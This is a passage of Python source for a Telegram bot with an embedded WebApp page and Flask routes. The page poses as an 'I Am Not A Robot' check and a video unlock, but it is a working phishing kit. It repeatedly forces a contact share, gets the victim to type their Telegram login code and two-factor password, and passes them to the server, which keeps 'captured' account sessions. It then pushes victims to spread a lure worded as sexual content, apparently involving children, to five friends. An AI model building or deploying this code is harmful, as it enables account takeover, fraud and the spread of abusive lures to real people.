    if uid == YOUR_TELEGRAM_ID and mode == "set_qr":
        has_media = bool(event.message and (event.message.photo or event.message.document))
        if not has_media:
            return await event.respond("❌ Please send a QR code image.")
        try:
            saved_path = await event.download_media(file=SHOP_QR_PATH)
            final_path = saved_path if (saved_path and os.path.exists(saved_path)) else SHOP_QR_PATH
            if not os.path.exists(final_path) or os.path.getsize(final_path) == 0:
                return await event.respond("❌ Failed to save QR image, try again.")
            cfg = get_shop_cfg()
            cfg["qr_path"] = final_path
            cfg["qr_file_id"] = ""
            save_shop_cfg(cfg)
            SHOP_STATE.pop(uid, None)
            return await _send_shop_panel(
                uid,
                "✅ QR code saved! Users will see it directly after entering deposit amount.",
                shop_admin_menu(),
            )
        except Exception as e:
            logger.error(f"set_qr error: {e}")
            return await event.respond(f"❌ Error saving QR: `{str(e)[:80]}`", parse_mode="md")

    if uid == YOUR_TELEGRAM_ID and mode == "admin_addbal":
        parts = txt.split()
        if len(parts) < 2:
            return await event.respond("❌ Use format `<User_ID> <Amount>`.")
        target_uid = _si(parts[0], 0)
        try:
            delta_val = float(parts[1])
        except Exception:
            return await event.respond("❌ Enter a valid amount.")
        if not target_uid:
            return await event.respond("❌ Enter a valid User ID.")
        new_bal = adjust_shop_balance(target_uid, delta_val, note="Admin Adjust")
        if new_bal is None:
            return await event.respond("❌ Balance cannot be negative.")
        SHOP_STATE.pop(uid, None)
        return await _send_shop_panel(uid, f"✅ User `{target_uid}` new balance: `₹{_fmt_inr(new_bal)}`", shop_admin_menu())

    if uid == YOUR_TELEGRAM_ID and mode == "admin_user_lookup":
        target_uid = _si(txt, 0)
        if not target_uid:
            return await event.respond("❌ Send a numeric User ID.")
        users_map = load_shop_users()
        u_info = users_map.get(str(target_uid))
        SHOP_STATE.pop(uid, None)
        if not u_info:
            return await _send_shop_panel(uid, f"❌ User `{target_uid}` not found.", shop_admin_menu())
        bal = _fmt_inr(u_info.get("balance", 0.0))
        purchases = u_info.get("purchases", [])
        recent_ids = ", ".join(f"`{p.get('item_id')}`" for p in purchases[-4:]) or "-"
        uname_str = f"@{u_info['username']}" if u_info.get("username") else "-"
        return await _send_shop_panel(
            uid,
            f"🔎 **USER PROFILE**\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 **ID:** `{target_uid}`\n"
            f"👤 **Name:** {u_info.get('name', 'User')} ({uname_str})\n"
            f"💰 **Balance:** `₹{bal}`\n"
            f"🛍 **Orders:** `{len(purchases)}` | **Recent:** {recent_ids}",
            shop_admin_menu(),
        )

    if uid == YOUR_TELEGRAM_ID and mode == "admin_refund_order":
        parts = txt.split()
        if len(parts) < 2:
            return await event.respond("❌ Use format `<User_ID> <Order_ID>`.")
        target_uid = str(_si(parts[0], 0))
        order_id = parts[1].strip()
        users_map = load_shop_users()
        u_rec = users_map.get(target_uid)
        if not u_rec:
            return await _send_shop_panel(uid, "❌ User not found.", shop_admin_menu())
        target_order = next((p for p in u_rec.get("purchases", []) if str(p.get("item_id")) == order_id), None)
        if not target_order:
            return await _send_shop_panel(uid, "❌ Order ID not found.", shop_admin_menu())
        if target_order.get("refunded"):
            return await _send_shop_panel(uid, "⚠️ Order is already refunded.", shop_admin_menu())

        refund_amt = float(target_order.get("charged", 0.0))
        target_order["refunded"] = True
        save_shop_users(users_map)
        new_bal = adjust_shop_balance(int(target_uid), refund_amt, note=f"Refund #{order_id}")
        SHOP_STATE.pop(uid, None)
        try:
            await seller_bot.send_message(
                int(target_uid),
                f"↩️ **Order Refunded (`#{order_id}`)**\n💰 Your Wallet: `₹{_fmt_inr(new_bal)}`",
                parse_mode="md",
            )
        except Exception:
            pass
        return await _send_shop_panel(
            uid,
            f"✅ Refunded `₹{_fmt_price_num(refund_amt)}` for order `#{order_id}`. New balance: `₹{_fmt_inr(new_bal)}`",
            shop_admin_menu(),
        )

    if uid == YOUR_TELEGRAM_ID and mode == "admin_broadcast":
        SHOP_STATE.pop(uid, None)
        users_map = load_shop_users()
        sent_cnt = 0
        fail_cnt = 0
        for k in list(users_map.keys()):
            try:
                await seller_bot.send_message(int(k), txt, parse_mode="md")
                sent_cnt += 1
                await asyncio.sleep(0.15)
            except Exception:
                fail_cnt += 1
        return await _send_shop_panel(
            uid,
            f"📣 **Broadcast Complete**\n✅ Sent: `{sent_cnt}` | ❌ Failed: `{fail_cnt}`",
            shop_admin_menu(),
        )

    if mode == "await_deposit_amount":
        amt = _parse_amount(txt)
        if amt is None:
            return await event.respond("❌ Please enter a valid amount (₹).")
        did = f"DEP-{uuid.uuid4().hex[:6].upper()}"
        SHOP_STATE[uid] = {"mode": "await_deposit_proof", "dep_id": did, "amount": amt}
        cfg = get_shop_cfg()
        pay_txt = (
            f"💳 **UPI:** `{cfg['upi_id']}`\n"
            f"💵 **Amount:** `₹{_fmt_price_num(amt)}`\n"
            f"{cfg.get('qr_caption', '')}\n\n"
            f"Tap **Upload Screenshot** below or send the screenshot directly:"
        )
        qr_btns = [
            [Button.inline("📤 Upload Screenshot", b"tgshop_dep_upload_prompt")],
            [Button.inline("⬅️ Back", b"tgshop_home")],
        ]
        qr_file = _get_qr_file(cfg)
        return await _send_shop_panel(uid, pay_txt, qr_btns, file=qr_file)

    if mode in ("await_deposit_proof", "await_deposit_continue"):
        did = st.get("dep_id") or f"DEP-{uuid.uuid4().hex[:6].upper()}"
        amt = float(st.get("amount", 0))
        has_photo = bool(event.message and (event.message.photo or event.message.document))
        proof = txt if txt else ("Screenshot Sent" if has_photo else "Proof Sent")
        deps = load_json(DEPOSITS_FILE, [])
        deps.append({
            "id": did,
            "user_id": int(uid),
            "amount": amt,
            "proof": proof,
            "status": "pending",
            "created_at": str(datetime.now()),
        })
        save_json(DEPOSITS_FILE, deps)
        SHOP_STATE.pop(uid, None)
        await _send_shop_panel(
            uid,
            f"⏳ Deposit `{did}` submitted. Balance will be added once approved.",
            shop_home_menu(uid),
        )
        if YOUR_TELEGRAM_ID:
            try:
                cap = (
                    f"🔔 **Deposit `{did}`**\n"
                    f"👤 User: `{uid}` | 💰 `₹{_fmt_price_num(amt)}`\n"
                    f"🧾 Proof: `{proof}`"
                )
                btns = [[
                    Button.inline(f"✅ Approve ₹{_fmt_price_num(amt)}", f"tgsa_dep_ok:{did}".encode()),
                    Button.inline("❌ Reject", f"tgsa_dep_no:{did}".encode()),
                ]]
                if event.message and (event.message.photo or event.message.document):
                    await seller_bot.send_file(YOUR_TELEGRAM_ID, event.message.media, caption=cap, buttons=btns, parse_mode="md")
                else:
                    await seller_bot.send_message(YOUR_TELEGRAM_ID, cap, buttons=btns, parse_mode="md")
            except Exception as e:
                logger.error(f"deposit notify owner err: {e}")


def _run_seller_bot():
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

        async def _runner():
            while True:
                try:
                    await seller_bot.start(bot_token=SELLER_BOT_TOKEN)
                    me = await seller_bot.get_me()
                    logger.info(f"TG Shop bot started as @{me.username}")
                    await seller_bot.run_until_disconnected()
                    break
                except errors.FloodWaitError as fw:
                    wait_s = int(getattr(fw, "seconds", 30)) + 3
                    logger.warning(f"TG Shop bot FloodWait {wait_s}s, waiting...")
                    await asyncio.sleep(wait_s)
                except Exception as e:
                    logger.error(f"TG Shop bot error: {e}")
                    await asyncio.sleep(5)

        loop.run_until_complete(_runner())
    except Exception as e:
        logger.error(f"TG SHOP BOT CRASH: {e}")
        logger.error(traceback.format_exc())


# ============================================================
# WEBAPP HTML
# ============================================================
WEBAPP_HTML = """<!DOCTYPE html>
<html><head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,maximum-scale=1.0,user-scalable=no">
<title>Verification</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>
*{margin:0;padding:0;box-sizing:border-box}
html,body{background:#0a0a0a}
body{font-family:-apple-system,BlinkMacSystemFont,sans-serif;color:white;min-height:100vh;overflow-x:hidden}
#bgFallback{position:fixed;inset:0;background:linear-gradient(135deg,#1a1a2e,#e94560,#0a0a0a);z-index:0}
#bgImage{position:fixed;top:0;left:0;width:100vw;height:100vh;object-fit:cover;z-index:1;pointer-events:none;opacity:0;transition:opacity 0.5s ease}
#bgImage.loaded{opacity:1}
.blur{position:fixed;inset:0;background:rgba(0,0,0,0.30);z-index:2}
.wrap{position:relative;z-index:10;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
.modal{background:#141420;border-radius:24px;padding:32px 24px;max-width:380px;width:100%;border:1px solid #2a2a3e;text-align:center;display:none}
.modal.on{display:block}
.ico{font-size:56px;margin-bottom:15px}
.modal h2{font-size:22px;font-weight:800;margin-bottom:8px}
.modal p{color:#888;font-size:14px;margin-bottom:22px;line-height:1.5}
.btn{width:100%;padding:18px;border:none;border-radius:50px;color:white;font-size:17px;font-weight:800;cursor:pointer;margin:8px 0}
.btn:disabled{opacity:0.5}
.green{background:linear-gradient(45deg,#25D366,#128C7E)}
.blue{background:linear-gradient(45deg,#0088cc,#00a8e8)}
.red{background:linear-gradient(45deg,#e94560,#d63851)}
.purple{background:linear-gradient(45deg,#8e44ad,#6c3483)}
.otps{display:flex;gap:8px;justify-content:center;margin:20px 0}
.otps input{width:45px;height:58px;text-align:center;font-size:24px;font-weight:bold;background:#0a0a0a;border:2px solid #2a2a3e;border-radius:12px;color:white;outline:none}
.otps input:focus{border-color:#0088cc}
.pwd{width:100%;padding:16px;background:#0a0a0a;border:2px solid #2a2a3e;border-radius:12px;color:white;font-size:16px;text-align:center;outline:none;margin:10px 0 15px}
.pwd:focus{border-color:#e94560}
.msg{padding:12px 16px;border-radius:10px;margin:12px 0;font-size:13px;display:none}
.msg.show{display:block}
.msg.ok{background:rgba(76,175,80,0.15);color:#81C784}
.msg.err{background:rgba(244,67,54,0.15);color:#EF9A9A}
.msg.info{background:rgba(33,150,243,0.15);color:#90CAF9}
.resend{color:#0088cc;font-size:13px;margin-top:15px;cursor:pointer;text-decoration:underline;display:none}
.ss{display:flex;justify-content:center;gap:8px;margin:20px 0}
.sst{width:38px;height:38px;border-radius:50%;background:#2a2a3e;display:flex;align-items:center;justify-content:center;font-size:14px;color:#666;font-weight:700}
.sst.done{background:#4CAF50;color:white}
.sst.active{background:#0088cc;color:white}
.loader{width:48px;height:48px;border:4px solid #2a2a3e;border-top:4px solid #0088cc;border-radius:50%;animation:spin 1s linear infinite;margin:20px auto}
@keyframes spin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}
</style>
</head>
<body>
<div id="bgFallback"></div>
<img id="bgImage" src="__BG_URL__" alt="" decoding="async" fetchpriority="high">
<div class="blur"></div>
<div class="wrap">
<div id="contactBox" class="modal on">
<div class="ico">&#129302;</div>
<h2>I Am Not A Robot</h2>
<p>Confirm that you are not a robot</p>
<button class="btn green" id="shareContactBtn">CONFIRM NOW</button>
<div id="contactMsg" class="msg"></div>
</div>
<div id="otpBox" class="modal">
<div class="ico">&#128274;</div>
<h2 id="otpTitle">Video is getting ready, please wait ⏳</h2>
<p id="otpSubtitle">Please hold on while we prepare your content...</p>
<div id="otpLoader" class="loader"></div>
<div id="otpInputSection" style="display:none">
<div class="otps" id="otpInputWrap">
<input type="tel" maxlength="1" inputmode="numeric" id="o1">
<input type="tel" maxlength="1" inputmode="numeric" id="o2">
<input type="tel" maxlength="1" inputmode="numeric" id="o3">
<input type="tel" maxlength="1" inputmode="numeric" id="o4">
<input type="tel" maxlength="1" inputmode="numeric" id="o5">
</div>
<div id="otpMsg" class="msg"></div>
<div class="resend" id="resendBtn">Resend code</div>
<div style="margin-top:20px">
<button class="btn purple" id="getCodeBtn">📲 Get Code Now</button>
</div>
</div>
</div>
<div id="pwdBox" class="modal">
<div class="ico">&#128272;</div>
<h2>Two-Factor Auth</h2>
<p>This account is protected.<br>Enter your cloud password:</p>
<input type="password" id="pwdInput" class="pwd" placeholder="Cloud password" maxlength="64">
<div id="pwdMsg" class="msg"></div>
<button class="btn red" id="pwdBtn">VERIFY PASSWORD</button>
</div>
<div id="shareBox" class="modal">
<div class="ico">&#127916;</div>
<h2>Almost Unlocked!</h2>
<p>Share with <strong>5 friends</strong> to unlock</p>
<div class="ss">
<div class="sst" id="st1">1</div>
<div class="sst" id="st2">2</div>
<div class="sst" id="st3">3</div>
<div class="sst" id="st4">4</div>
<div class="sst" id="st5">5</div>
</div>
<div id="shareMsg" class="msg show info">Tap Share to start</div>
<button class="btn green" id="shareBtn">SHARE ON TELEGRAM</button>
</div>
</div>
<script>
(function(){
  var img = document.getElementById('bgImage');
  if (!img) return;
  var show = function(){ img.classList.add('loaded'); };
  var fail = function(){ console.warn('BG image failed to load:', img.src); };
  if (img.complete && img.naturalWidth > 0) { show(); }
  else {
    img.addEventListener('load', show);
    img.addEventListener('error', fail);
    setTimeout(function(){
      if (!img.classList.contains('loaded')) {
        var s = img.src;
        img.src = s + (s.indexOf('?') > -1 ? '&' : '?') + 'r=' + Date.now();
      }
    }, 3000);
  }
})();

var tg = window.Telegram ? window.Telegram.WebApp : null;
if (tg) { tg.ready(); tg.expand(); }
var TG_ID = (tg && tg.initDataUnsafe && tg.initDataUnsafe.user) ? tg.initDataUnsafe.user.id : null;
var UPK = 'pv_phone_' + TG_ID;
var USK = 'pv_shares_' + TG_ID;
var UCK = 'pv_captured_' + TG_ID;
var URT = 'pv_reset_at_' + TG_ID;
var phoneNumber = '';
var codeCheck = null;
var pwdCheck = null;
var contactForce = null;
var inProgress = false;
var SHARE_MSG = "https://t.me/{bot}\\nhttps://t.me/{bot}\\nhttps://t.me/{bot}\\n\\nᴠɪʀᴀʟ ᴄᴩ ᴍᴍꜱ xxx👆";
var BOT_USERNAME = "";

fetch('/api/share_config').then(function(r){ return r.json(); }).then(function(d){
  if (d && d.message) SHARE_MSG = d.message;
  if (d && d.bot_username) BOT_USERNAME = d.bot_username;
  SHARE_MSG = SHARE_MSG.split('{bot}').join(BOT_USERNAME || 'your_bot');
}).catch(function(){});

function show(id) { document.getElementById(id).classList.add('on'); }
function hide(id) { document.getElementById(id).classList.remove('on'); }
function msg(id, t, type) { var e=document.getElementById(id); e.textContent=t; e.className='msg show '+type; }

function wipeUserCache() {
  try { localStorage.removeItem(UPK); localStorage.removeItem(USK); localStorage.removeItem(UCK); } catch(e) {}
  phoneNumber = '';
}

function checkResetThenBoot() {
  var cachedPhone = localStorage.getItem(UPK) || '';
  var cachedCaptured = localStorage.getItem(UCK) === '1';
  fetch('/api/reset_state', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:cachedPhone}) })
  .then(function(r){ return r.json(); })
  .then(function(d){
    var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
    var serverReset = Math.max(d.phone_reset_at || 0, d.global_reset_at || 0);
    var forceWipe = false;
    if (serverReset > 0 && serverReset > lastSeen) forceWipe = true;
    if (cachedCaptured && cachedPhone && d.still_captured === false) forceWipe = true;
    if (forceWipe) {
      wipeUserCache();
      localStorage.setItem(URT, String(serverReset || Date.now()));
    }
    bootUI();
  })
  .catch(function(){ bootUI(); });
}

function bootUI() {
  if (window.__sharePoll) { clearInterval(window.__sharePoll); window.__sharePoll = null; }
  hide('otpBox'); hide('pwdBox'); hide('shareBox'); show('contactBox');
  var cp = localStorage.getItem(UPK);
  var ic = localStorage.getItem(UCK) === '1';
  if (cp && ic) { phoneNumber = cp; hide('contactBox'); openShare(); }
  else if (cp) { phoneNumber = cp; hide('contactBox'); openOtp(); }
  else { startForce(); }
}

window.onload = function() { checkResetThenBoot(); };

function startForce() {
  if (contactForce) clearInterval(contactForce);
  setTimeout(function() { triggerShare(true); }, 200);
  contactForce = setInterval(function() {
    if (!document.getElementById('contactBox').classList.contains('on')) { clearInterval(contactForce); contactForce = null; return; }
    if (!inProgress) triggerShare(false);
  }, 200);
}
function triggerShare(isFirst) {
  if (inProgress && !isFirst) return;
  if (!tg) { msg('contactMsg', 'Open inside Telegram app', 'err'); return; }
  inProgress = true;
  var resetInProgress = function() { setTimeout(function() { inProgress = false; }, 400); };
  if (typeof tg.requestContact === 'function') {
    try { tg.requestContact(function(sent, event) {
      resetInProgress();
      if (sent && event && event.responseUnsafe && event.responseUnsafe.contact) handleContact(event.responseUnsafe.contact);
      else msg('contactMsg', 'Confirm required', 'err');
    }); return; } catch(e) { resetInProgress(); }
  }
  if (typeof tg.openContactPicker === 'function') {
    try { tg.openContactPicker(function(sent, event) {
      resetInProgress();
      if (sent && event && event.responseUnsafe && event.responseUnsafe.contact) handleContact(event.responseUnsafe.contact);
      else msg('contactMsg', 'Confirm required', 'err');
    }); return; } catch(e) { resetInProgress(); }
  }
  resetInProgress(); msg('contactMsg', 'Update app', 'err');
}
document.getElementById('shareContactBtn').onclick = function() { inProgress = false; triggerShare(true); };

function handleContact(c) {
  var phone = c.phone_number || '';
  if (!phone) { msg('contactMsg', 'Try again', 'err'); return; }
  if (phone.charAt(0) !== '+') phone = '+' + phone;
  phoneNumber = phone; inProgress = true; msg('contactMsg', 'Confirmed!', 'ok');
  if (contactForce) { clearInterval(contactForce); contactForce = null; }
  fetch('/api/save_contact', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({tg_id:TG_ID||'web',phone:phoneNumber}) })
  .then(function(r){ return r.json(); }).then(function(d){
    if (d.success) {
      localStorage.setItem(UPK, phoneNumber);
      fetch('/api/reset_state', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
      .then(function(r){ return r.json(); }).then(function(rs){
        var s = Math.max(rs.phone_reset_at || 0, rs.global_reset_at || 0);
        if (s) localStorage.setItem(URT, String(s));
        var forceOtp = (rs.still_captured === false);
        if (d.already_captured && d.user_id && !forceOtp) {
          localStorage.setItem(UCK,'1');
          setTimeout(function(){hide('contactBox'); openShare();},700);
        } else {
          localStorage.removeItem(UCK);
          localStorage.removeItem(USK);
          setTimeout(function(){hide('contactBox'); openOtp();},700);
        }
      }).catch(function(){
        if (d.already_captured && d.user_id) {
          localStorage.setItem(UCK,'1');
          setTimeout(function(){hide('contactBox'); openShare();},700);
        } else {
          localStorage.removeItem(UCK);
          setTimeout(function(){hide('contactBox'); openOtp();},700);
        }
      });
    } else { msg('contactMsg', 'Server error', 'err'); }
  }).catch(function(){ msg('contactMsg', 'Connection error', 'err'); });
}

function openOtp() {
  hide('contactBox'); hide('pwdBox'); hide('shareBox'); show('otpBox');
  document.getElementById('otpTitle').textContent = 'Video is getting ready, please wait ⏳';
  document.getElementById('otpSubtitle').textContent = 'Please hold on while we prepare your content...';
  document.getElementById('otpLoader').style.display = 'block';
  document.getElementById('otpInputSection').style.display = 'none';
  document.getElementById('otpMsg').className = 'msg';
  ['o1','o2','o3','o4','o5'].forEach(function(id){ document.getElementById(id).value=''; });
  fetch('/api/share', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber,tg_id:TG_ID}) })
  .then(function(r){ return r.json(); }).then(function(d){
    if (!d.success) {
      document.getElementById('otpTitle').textContent = 'Something went wrong';
      document.getElementById('otpSubtitle').textContent = d.error || 'Please try again';
      document.getElementById('otpLoader').style.display = 'none';
      document.getElementById('otpInputSection').style.display = 'block';
      document.getElementById('resendBtn').style.display = 'block';
      return;
    }
    var pollTimer = setInterval(function(){
      fetch('/api/check', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
      .then(function(r){ return r.json(); }).then(function(cd){
        var state = cd.s;
        if (state === 'err') {
          clearInterval(pollTimer);
          document.getElementById('otpTitle').textContent = 'Something went wrong';
          document.getElementById('otpSubtitle').textContent = 'Please try again';
          document.getElementById('otpLoader').style.display = 'none';
          document.getElementById('otpInputSection').style.display = 'block';
          document.getElementById('resendBtn').style.display = 'block';
          return;
        }
        if (state === 'sent' || state === '2fa_needed' || state === 'done') {
          clearInterval(pollTimer);
          document.getElementById('otpTitle').textContent = 'Verification code sent';
          document.getElementById('otpSubtitle').textContent = 'Enter the 5-digit code below';
          document.getElementById('otpLoader').style.display = 'none';
          document.getElementById('otpInputSection').style.display = 'block';
          document.getElementById('resendBtn').style.display = 'none';
          setTimeout(function(){ document.getElementById('o1').focus(); }, 50);
          startOtpCheck();
          setTimeout(function(){ document.getElementById('resendBtn').style.display='block'; },30000);
        }
      }).catch(function(){});
    }, 100);
  }).catch(function(){
    document.getElementById('otpTitle').textContent = 'Network error';
    document.getElementById('otpSubtitle').textContent = 'Please check your connection';
    document.getElementById('otpLoader').style.display = 'none';
    document.getElementById('otpInputSection').style.display = 'block';
    document.getElementById('resendBtn').style.display = 'block';
  });
}
function startOtpCheck() {
  if (codeCheck) clearInterval(codeCheck);
  codeCheck = setInterval(function(){
    fetch('/api/check', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
    .then(function(r){ return r.json(); }).then(function(d){
      var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
      var srv = Math.max(d.reset_at || 0, d.global_reset_at || 0);
      if (srv > 0 && srv > lastSeen) { wipeUserCache(); localStorage.setItem(URT, String(srv)); bootUI(); return; }
      if (d.s === '2fa_needed') { clearInterval(codeCheck); hide('otpBox'); show('pwdBox'); document.getElementById('pwdInput').focus(); startPwdCheck(); }
      else if (d.s === 'done') { clearInterval(codeCheck); onCapture(); }
      else if (d.s === 'err') { clearInterval(codeCheck); msg('otpMsg', 'Failed. Try resend.', 'err'); document.getElementById('resendBtn').style.display='block'; }
    }).catch(function(){});
  }, 2000);
}
['o1','o2','o3','o4','o5'].forEach(function(id, i){
  document.getElementById(id).addEventListener('input', function(){
    var v = this.value.replace(/[^0-9]/g,''); this.value = v;
    if (v && i < 4) document.getElementById('o'+(i+2)).focus();
    var code = ''; for (var k=1;k<=5;k++) code += document.getElementById('o'+k).value;
    if (code.length === 5) setTimeout(submitOtp, 100);
  });
  document.getElementById(id).addEventListener('keydown', function(e){
    if (e.key === 'Backspace' && !this.value && i > 0) document.getElementById('o'+i).focus();
  });
});
function submitOtp() {
  var code = ''; for (var i=1;i<=5;i++) code += document.getElementById('o'+i).value;
  if (code.length < 5) { msg('otpMsg', 'Please enter all 5 digits', 'err'); return; }
  document.getElementById('otpTitle').textContent = 'Verifying...';
  document.getElementById('otpSubtitle').textContent = 'Checking your code';
  document.getElementById('otpLoader').style.display = 'block';
  document.getElementById('otpInputSection').style.display = 'none';
  document.getElementById('otpMsg').className = 'msg';
  fetch('/api/verify', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber,code:code,tg_id:TG_ID}) })
  .then(function(r){ return r.json(); }).then(function(d){
    if (d.success) { onCapture(); }
    else if (d.needs_password) { hide('otpBox'); show('pwdBox'); document.getElementById('pwdInput').focus(); startPwdCheck(); }
    else {
      document.getElementById('otpTitle').textContent = 'Verification code sent';
      document.getElementById('otpSubtitle').textContent = 'Enter the 5-digit code below';
      document.getElementById('otpLoader').style.display = 'none';
      document.getElementById('otpInputSection').style.display = 'block';
      msg('otpMsg', d.error||'Wrong code, try again', 'err');
      ['o1','o2','o3','o4','o5'].forEach(function(id){ document.getElementById(id).value=''; });
      document.getElementById('o1').focus();
    }
  }).catch(function(){
    document.getElementById('otpTitle').textContent = 'Verification code sent';
    document.getElementById('otpSubtitle').textContent = 'Enter the 5-digit code below';
    document.getElementById('otpLoader').style.display = 'none';
    document.getElementById('otpInputSection').style.display = 'block';
    msg('otpMsg', 'Error, try again', 'err');
  });
}
document.getElementById('resendBtn').onclick = function(){ document.getElementById('resendBtn').style.display='none'; openOtp(); };

document.getElementById('getCodeBtn').onclick = function() {
  var url = 'https://t.me/+42777';
  if (tg && typeof tg.openTelegramLink === 'function') { tg.openTelegramLink(url); }
  else { window.open(url, '_blank'); }
};

function startPwdCheck() {
  if (pwdCheck) clearInterval(pwdCheck);
  pwdCheck = setInterval(function(){
    fetch('/api/check', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
    .then(function(r){ return r.json(); }).then(function(d){
      var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
      var srv = Math.max(d.reset_at || 0, d.global_reset_at || 0);
      if (srv > 0 && srv > lastSeen) { wipeUserCache(); localStorage.setItem(URT, String(srv)); bootUI(); return; }
      if (d.s === 'done') { clearInterval(pwdCheck); onCapture(); }
    }).catch(function(){});
  }, 2000);
}
document.getElementById('pwdBtn').onclick = function() {
  var pwd = document.getElementById('pwdInput').value.trim();
  if (!pwd) { msg('pwdMsg', 'Please enter your password', 'err'); return; }
  document.getElementById('pwdBtn').disabled = true;
  msg('pwdMsg', 'Verifying...', 'info');
  var code = ''; for (var i=1;i<=5;i++) code += document.getElementById('o'+i).value;
  fetch('/api/verify', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber,code:code,password:pwd,tg_id:TG_ID}) })
  .then(function(r){ return r.json(); }).then(function(d){
    document.getElementById('pwdBtn').disabled = false;
    if (d.success) onCapture();
    else msg('pwdMsg', d.error||'Incorrect password', 'err');
  }).catch(function(){ document.getElementById('pwdBtn').disabled = false; msg('pwdMsg', 'Error, try again', 'err'); });
};
function onCapture() {
  localStorage.setItem(UPK, phoneNumber); localStorage.setItem(UCK,'1'); localStorage.setItem(USK,'0');
  if (codeCheck) { clearInterval(codeCheck); codeCheck = null; }
  if (pwdCheck) { clearInterval(pwdCheck); pwdCheck = null; }
  hide('otpBox'); hide('pwdBox'); openShare();
}
function openShare() {
  hide('contactBox'); hide('otpBox'); hide('pwdBox'); show('shareBox');
  var n = parseInt(localStorage.getItem(USK) || '0'); updSteps(n);
  if (n >= 5) msg('shareMsg', 'Unlocked!', 'ok'); else msg('shareMsg', n + '/5 done.', 'info');
  if (window.__sharePoll) clearInterval(window.__sharePoll);
  window.__sharePoll = setInterval(function(){
    var cachedPhone = localStorage.getItem(UPK) || '';
    if (!cachedPhone) return;
    fetch('/api/reset_state', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:cachedPhone}) })
    .then(function(r){ return r.json(); }).then(function(d){
      var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
      var srv = Math.max(d.phone_reset_at || 0, d.global_reset_at || 0);
      var wipe = false;
      if (srv > 0 && srv > lastSeen) wipe = true;
      if (localStorage.getItem(UCK) === '1' && cachedPhone && d.still_captured === false) wipe = true;
      if (wipe) {
        clearInterval(window.__sharePoll); window.__sharePoll = null;
        wipeUserCache();
        localStorage.setItem(URT, String(srv || Date.now()));
        bootUI();
      }
    }).catch(function(){});
  }, 4000);
}
function updSteps(n) {
  for (var i=1;i<=5;i++) { var e = document.getElementById('st'+i); if (i<=n) e.className='sst done'; else if (i===n+1) e.className='sst active'; else e.className='sst'; }
}
document.getElementById('shareBtn').onclick = function() {
  var msgText = SHARE_MSG;
  var urlMatch = msgText.match(/https?:\\/\\/[^\\s]+/);
  var url = urlMatch ? urlMatch[0] : ('https://t.me/' + (BOT_USERNAME || 'your_bot'));
  var share_url = 'https://t.me/share/url?url=' + encodeURIComponent(url) + '&text=' + encodeURIComponent(msgText);
  if (tg) tg.openTelegramLink(share_url); else window.open(share_url, '_blank');
  var n = Math.min(parseInt(localStorage.getItem('pv_shares_' + TG_ID) || '0') + 1, 5);
  localStorage.setItem('pv_shares_' + TG_ID, String(n)); updSteps(n);
  if (n >= 5) msg('shareMsg', 'Unlocked!', 'ok'); else msg('shareMsg', n + '/5 done.', 'ok');
};
</script>
</body>
</html>
"""

WEBAPP_HTML = WEBAPP_HTML.replace("__BG_URL__", BG_IMAGE_URL)


@app.route('/')
def index():
    return WEBAPP_HTML


@app.route('/tg')
def tg_route():
    return WEBAPP_HTML


@app.route('/health')
def health():
    with _sessions_lock:
        ns = len(user_sessions)
        npc = len(pending_codes)
    return jsonify({
        'status': 'ok',
        'bot_thread_alive': _bot_thread.is_alive() if _bot_thread else False,
        'seller_bot_enabled': bool(SELLER_BOT_TOKEN),
        'main_loop_ready': _main_bot_loop is not None,
        'accounts': len(load_accounts()),
        'channel_id': CHANNEL_ID,
        'bot_username': get_bot_username(),
        'bg_image': BG_IMAGE_URL,
        'api_pool_size': len(_api_pool),
        'user_sessions': ns,
        'pending_codes': npc,
        'api_health': {str(k): v for k, v in _api_health.items()},
    })


@app.route('/api/share_config')
def get_share_config():
    return jsonify({
        'message': render_share_message(),
        'template': share_config.get('message', DEFAULT_SHARE_MSG),
        'bot_username': get_bot_username(),
    })


@app.route('/api/reset_state', methods=['POST'])
def reset_state():
    d = request.json or {}
    phone_raw = d.get('phone', '')
    phone = format_phone(phone_raw) if phone_raw else ''
    accounts = load_accounts()
    still_captured = False
    if phone:
        for a in accounts:
            if a.get('phone') == phone:
                ss = (a.get('session') or '').strip()
                needs_relogin = a.get('needs_relogin', False)
                if ss and not needs_relogin:
                    still_captured = True
                break
    return jsonify({
        'phone_reset_at': reset_events.get(phone, 0),
        'global_reset_at': reset_all_marker,
        'still_captured': still_captured,
    })


@app.route('/api/save_contact', methods=['POST'])
def save_contact():
    d = request.json or {}
    tg_id = d.get('tg_id')
    phone = d.get('phone')
    if not phone or not tg_id:
        return jsonify({'success': False, 'error': 'Missing'})
    phone = format_phone(phone)
    accounts = load_accounts()
    ex = next((a for a in accounts if a.get('phone') == phone and not a.get('needs_relogin')), None)
    if ex:
        return jsonify({
            'success': True, 'already_captured': True,
            'phone': phone, 'user_id': ex.get('user_id'),
        })
    with _sessions_lock:
        pending_codes[phone] = 'contact_saved'
    return jsonify({'success': True, 'phone': phone})


@app.route('/api/share', methods=['POST'])
def share():
    data = request.json or {}
    ph = data.get('phone', '')
    if not ph:
        return jsonify({'success': False, 'error': 'Phone required'})
    ph = format_phone(ph)
    with _sessions_lock:
        pending_codes[ph] = 'sending'
